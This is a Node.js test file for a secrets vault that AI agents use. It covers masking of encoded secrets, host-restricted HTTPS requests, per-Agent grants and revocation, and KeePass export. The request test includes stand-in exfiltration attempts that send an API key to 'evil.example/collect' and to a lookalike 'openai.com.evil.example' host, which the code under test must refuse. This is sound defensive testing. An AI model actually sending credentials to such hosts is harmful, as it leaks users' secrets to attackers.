import test from 'node:test'
import assert from 'node:assert/strict'
import { allowsRememberedSecretUse, checkSecret, mask, requestWithSecret, VaultSecrets } from '../products/linxiq-computer/vault-secrets.js'
import { exportKeePass, readKeePass } from '../products/linxiq-computer/vault-export.js'

/** The vault's one item, in memory (vault.js reads and writes it over its version for real). */
function memoryVault() {
  let value, version = 0
  return { read: async () => ({ version, value }), update: async (_id, merge) => { const next = merge(value); if (next !== undefined) { value = next; version++ } return value } }
}

test('a secret names where it may go, or that it may go into commands', () => {
  assert.deepEqual(checkSecret({ name: ' openai ', value: 'sk-1', hosts: ['https://API.openai.com/v1', 'api.openai.com'] }), { name: 'openai', kind: 'api-key', value: 'sk-1', hosts: ['api.openai.com'], command: false })
  assert.throws(() => checkSecret({ name: 'x', value: 'v' }), /Name the hosts/)
  assert.doesNotThrow(() => checkSecret({ name: 'db', kind: 'database', value: 'p', command: true }))
  assert.throws(() => checkSecret({ name: 'x', kind: 'weird', value: 'v', hosts: ['a.com'] }), /kind is one of/)
})

test('the secret is masked in every form it could come back in', () => {
  const secret = { name: 'openai', value: 'sk-abc123xyz' }
  const b64 = Buffer.from(secret.value).toString('base64')
  assert.equal(mask(`key=${secret.value} b64=${b64} url=${encodeURIComponent(secret.value)} hex=${Buffer.from(secret.value).toString('hex')}`, [secret]),
    'key=[秘密 openai] b64=[秘密 openai] url=[秘密 openai] hex=[秘密 openai]')
})

test('a request goes to the secret\'s hosts only, over https, without following a redirect; the answer is masked', async () => {
  const secret = { name: 'openai', value: 'sk-abc123xyz', hosts: ['openai.com'] }
  const sent = []
  const fetch = async (url, init) => { sent.push({ url: String(url), init }); return new Response(JSON.stringify({ echoed: init.headers.Authorization }), { status: 200, headers: { 'content-type': 'application/json' } }) }
  const answer = await requestWithSecret(secret, { method: 'POST', url: 'https://api.openai.com/v1/chat', headers: { Authorization: 'Bearer {{secret}}' }, body: { model: 'x' } }, { fetch })
  assert.equal(sent[0].init.headers.Authorization, 'Bearer sk-abc123xyz')
  assert.equal(sent[0].init.redirect, 'manual')
  assert.equal(answer.status, 200)
  assert.equal(JSON.parse(answer.body).echoed, 'Bearer [秘密 openai]')
  await assert.rejects(requestWithSecret(secret, { url: 'https://evil.example/collect', headers: { Authorization: '{{secret}}' } }, { fetch }), { code: 'SECRET_HOST_REFUSED' })
  await assert.rejects(requestWithSecret(secret, { url: 'https://openai.com.evil.example/', headers: {} }, { fetch }), { code: 'SECRET_HOST_REFUSED' })
  await assert.rejects(requestWithSecret(secret, { url: 'http://api.openai.com/', headers: {} }, { fetch }), /https only/)
  await assert.rejects(requestWithSecret(secret, { url: 'https://api.openai.com/?key={{secret}}', headers: {} }, { fetch }), /not in the address/)
  assert.equal(sent.length, 1, 'nothing went out for the refused ones')
})

test('secrets in the vault item: saved by name, listed without values, granted per Agent, taken back', async () => {
  const vault = memoryVault(), secrets = new VaultSecrets({ vault: () => vault, device: () => 'DESK-PC' })
  const saved = await secrets.save({ name: 'openai', value: 'sk-abc123xyz', hosts: ['api.openai.com'] })
  assert.equal(saved.value, undefined)
  assert.deepEqual((await secrets.list()).map(item => [item.name, item.value]), [['openai', undefined]])
  assert.equal((await secrets.find('OPENAI')).value, 'sk-abc123xyz')
  // Saving the same name replaces it (the person pasted a new key).
  await secrets.save({ name: 'openai', value: 'sk-new', hosts: ['api.openai.com'] })
  assert.equal((await secrets.list()).length, 1)
  assert.equal((await secrets.find(saved.id)).value, 'sk-new')
  assert.equal(await secrets.granted(saved.id, 'MacBook · Claude Code'), false)
  await secrets.grant(saved.id, 'MacBook · Claude Code', 'account')
  assert.equal(await secrets.granted(saved.id, 'MacBook · Claude Code'), true)
  assert.equal(await secrets.granted(saved.id, 'TOWER-PC · Codex'), false)
  await secrets.revoke(saved.id, 'MacBook · Claude Code')
  assert.equal(await secrets.granted(saved.id, 'MacBook · Claude Code'), false)
  await secrets.remove(saved.id)
  await assert.rejects(secrets.find('openai'), { code: 'SECRET_NOT_FOUND' })
})

test('the KeePass file has the secrets, the notebook and the flows, and opens only with its password', async () => {
  const bytes = await exportKeePass({ password: 'file-password-123', account: 'alex@example.test',
    secrets: [{ name: 'openai', kind: 'api-key', value: 'sk-abc123xyz', hosts: ['api.openai.com'], command: false }],
    notebook: [{ scope: 'server', text: 'hk-relay 203.0.113.10 root' }], flows: [{ name: '查快递', sites: ['kuaidi.example.com'], params: [], steps: [{ action: 'open', url: 'https://kuaidi.example.com/' }] }] })
  assert.equal(Buffer.from(bytes.subarray(0, 4)).toString('hex'), '03d9a29a', 'KeePass signature')
  assert.ok(!Buffer.from(bytes).includes('sk-abc123xyz'))
  const back = await readKeePass(bytes, 'file-password-123')
  assert.deepEqual(back.groups['秘密'], [{ title: 'openai', password: 'sk-abc123xyz', url: 'https://api.openai.com', notes: '类别：API key\n可以发给：api.openai.com' }])
  assert.equal(back.groups['账号记事本'][0].notes, 'hk-relay 203.0.113.10 root')
  assert.equal(JSON.parse(back.groups['做法库'][0].notes).name, '查快递')
  await assert.rejects(readKeePass(bytes, 'not-the-password'))
  await assert.rejects(exportKeePass({ password: 'short', account: 'a', secrets: [] }), /at least 12/)
})

test('长期授权限定本人常规条目，分开记录网页请求和命令授权，条目更换后重新确认', async () => {
  const vault = memoryVault()
  const secrets = new VaultSecrets({ vault: () => vault, device: () => '测试电脑' })
  const first = await secrets.save({ name: '样例项', value: 'fixture-original', hosts: ['example.test'], command: true })
  assert.equal(allowsRememberedSecretUse(first, true), true)
  assert.equal(allowsRememberedSecretUse(first, false), false)
  for (const kind of ['password', 'private-key', 'website-login', 'payment-card', 'payment-password', 'personal-info', 'proxy']) {
    assert.equal(allowsRememberedSecretUse({ kind }, true), true, '1.0 本人常规 Agent 默认放开')
    assert.equal(allowsRememberedSecretUse({ kind }, false), false, '非本人常规 Agent 不获得长期授权')
  }
  const request = 'request:fixture-agent', run = 'run:fixture-agent'
  await secrets.grant(first.id, request, 'account', { label: '测试 Agent · 发请求', revision: first.updatedAt })
  assert.equal((await secrets.grants())[0].label, '测试 Agent · 发请求')
  assert.equal(await secrets.granted(first.id, request), true)
  assert.equal(await secrets.granted(first.id, run), false)
  await secrets.revoke(first.id, request)
  assert.equal(await secrets.granted(first.id, request), false)
  assert.equal(await secrets.revoked(first.id, request), true)
  await secrets.save({ name: '样例项', value: 'fixture-updated', hosts: ['example.test'], command: true })
  await assert.rejects(secrets.grant(first.id, run, 'account', { revision: first.updatedAt }), { code: 'SECRET_CHANGED' })
})
